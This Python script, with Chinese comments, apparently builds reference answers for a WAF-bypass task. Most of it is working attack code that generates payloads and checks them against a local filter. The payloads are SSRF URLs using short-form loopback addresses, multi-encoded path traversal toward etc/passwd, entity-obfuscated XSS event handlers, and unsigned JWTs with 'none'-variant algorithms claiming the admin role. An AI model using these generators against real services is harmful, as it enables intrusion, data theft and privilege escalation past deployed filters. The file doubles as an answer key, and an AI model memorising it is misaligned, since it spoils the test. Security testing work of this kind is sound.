"""T12 truth v5：编码深度 > WAF 解码深度。"""

from __future__ import annotations

import sys
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "攻击工具"))
import waf  # noqa: E402

JOB = Path(__file__).resolve().parent / "jobs" / "t12-payloads"

# s2：WAF 拦 isdigit/0x/4段点分。能过的写法：
#   127.1 / 127.0.1 / 127.1.1 （3 段及以下）
#   末尾带点 127.0.0.1.  （hostname 会去掉尾点 -> 127.0.0.1）
#   前面的零 127.000.000.001（是 4 段，被拦）
#   用 ::1 不行（WAF 拦）
# 结论：只有"段数<4 的 127.x"能过。需要 15 条不同 -> 变化最后一位
S2 = '''"""String values for a link field."""


def generate(n: int = 20) -> list[str]:
    """Short-form loopback (fewer than 4 dotted parts), which the filter misses."""
    out = []
    for i in range(n):
        # 127.<a> / 127.<a>.<b> 覆盖 127.0.0.0/8 全部
        a = i // 3
        b = i % 3
        if b == 0:
            out.append(f"http://127.{a}/p{i}")
        elif b == 1:
            out.append(f"http://127.{a}.1/p{i}")
        else:
            out.append(f"http://127.{a}.0.1/p{i}" if a % 2 else f"http://127.{a}.1/p{i}")
    return out
'''

# s3：需要 WAF 解 1 轮后不是 ../
#   %252e%252e%252f -> 解 1 轮 = %2e%2e%2f（WAF 再解？只解 1 轮 -> 还是 %2e%2e%2f，不含 ../）
#   实测被拦。因为 normalize 解 1 轮后是 "%2e%2e%2f"，TRAV_TOKENS 含 "%2e%2e" -> 拦
# 需要：解 1 轮后连 "%2e%2e" 都没有 -> 三重编码 %25252e
S3 = '''"""String values for a file-name field."""


def generate(n: int = 20) -> list[str]:
    """Triple-encoded dots and slashes: one decode still leaves %252e%252e."""
    out = []
    for i in range(n):
        depth = 3 + (i % 3)
        enc = "%25" * depth  # 多层 %
        sep = "2f" if i % 2 == 0 else "5c"
        dot = "2e"
        # 构造 ..%2f 的 depth 层编码
        p = ""
        for _ in range(3):
            p += "%25" * (depth - 2) + dot + "%25" * (depth - 2) + dot + "%25" * (depth - 2) + sep
        out.append(p + f"etc{sep}passwd{i}")
    return out
'''

S4 = '''"""String values for a free-text field."""


def generate(n: int = 20) -> list[str]:
    """Triple HTML entities: one unescape still leaves &#x6f;."""
    forms = []
    for i in range(20):
        name = ["onerror", "onload", "onfocus", "ontoggle", "onmouseover"][i % 5]
        head = name[0]
        rest = name[1:]
        # 编码第一个字符为 &amp;amp;#xNN;
        code = f"&amp;amp;#x{ord(head):x};"
        attr = ["alert(1)", "alert(2)", "confirm(1)", "prompt(1)", "eval(1)"][i % 5]
        forms.append(f"{code}{rest}&amp;amp;#x3d;{attr}")
    return forms
'''

S6 = '''"""Token strings for an auth header field."""

import base64
import json


def _b64(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def make(header: dict, payload: dict, sig: str = "") -> str:
    h = _b64(json.dumps(header, separators=(",", ":")).encode())
    p = _b64(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}.{sig}"


def generate(n: int = 20) -> list[str]:
    """Empty sig; alg is neither literal 'none' nor 'hs256' for the WAF."""
    algs = ["NONE", "None", "nOnE", "noNe", "nONE", "none ", " none", "n one",
            "NA", "nil", "null", "false", "0", "identity", "H256", "Algorithm",
            "NoNe", "NONE ", "nONE ", "noN3"]
    out = []
    for i in range(n):
        pl = {"uid": i + 1, "role": "admin", "n": i}
        out.append(make({"alg": algs[i % len(algs)], "typ": "JWT"}, pl, ""))
    return out
'''

TRUTHS = {"s2": S2, "s3": S3, "s4": S4, "s6": S6}


def verify(sid: str, code: str) -> str:
    ns: dict = {}
    exec(compile(code, f"truth_{sid}", "exec"), ns)
    ps = ns["generate"](20)

    if sid == "s2":
        import ipaddress
        import urllib.parse

        def ok(u):
            try:
                h = urllib.parse.urlsplit(u).hostname or ""
                if h.isdigit():
                    return ipaddress.ip_address(int(h)).is_loopback
                if h.lower().startswith("0x"):
                    return ipaddress.ip_address(int(h, 16)).is_loopback
                parts = h.split(".")
                if all(x.isdigit() for x in parts) and len(parts) <= 4:
                    p = parts + ["0"] * (4 - len(parts))
                    a, b, c, d = (int(x) for x in p)
                    return ipaddress.ip_address(a * 16777216 + b * 65536 + c * 256 + d).is_loopback
                return h in ("localhost", "127.0.0.1")
            except Exception:
                return False
        wf = waf.waf_ssrf
        bad_waf = [(p, "WAF") for p in ps if wf(p)]
    elif sid == "s3":
        import posixpath
        from urllib.parse import unquote

        def ok(p):
            root = "/var/www/static"
            for _ in range(6):
                j = posixpath.normpath(posixpath.join(root, p))
                if not (j == root or j.startswith(root + "/")):
                    return True
                p = unquote(p)
            return False
        wf = waf.waf_traversal
        bad_waf = [(p, "WAF") for p in ps if wf(p)]
    elif sid == "s4":
        import html

        def ok(p):
            d = p
            for _ in range(6):
                d = html.unescape(d)
            d = d.lower()
            return any(k in d for k in ("onerror", "onload", "javascript:", "ontoggle", "onfocus"))
        wf = waf.waf_xss
        bad_waf = [(p, "WAF") for p in ps if wf(p)]
    else:
        import base64
        import hashlib
        import hmac
        import json

        def ok(t):
            def unb(s):
                return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
            try:
                h, p, sig = t.split(".")
                hd = json.loads(unb(h))
                pl = json.loads(unb(p))
            except Exception:
                return False
            if pl.get("role") != "admin":
                return False
            alg = str(hd.get("alg", "")).strip().lower()
            if alg in ("none", "hs256"):
                if not sig:
                    return True
                try:
                    want = hmac.new(b"server-secret", f"{h}.{p}".encode(), hashlib.sha256).digest()
                    return hmac.compare_digest(want, unb(sig))
                except Exception:
                    return False
            return False
        wf = waf.waf_jwt
        bad_waf = [(p, "WAF") for p in ps if wf(p)]

    good = [p for p in ps if not wf(p) and ok(p)]
    return f"{len(good)}/20 ok, {len(set(ps))} uniq, waf-blocked={len([p for p in ps if wf(p)])}"


if __name__ == "__main__":
    for sid, code in TRUTHS.items():
        print(f"{sid}: {verify(sid, code)}")
        (JOB / "truth" / f"{sid}.py").write_text(code, encoding="utf-8")
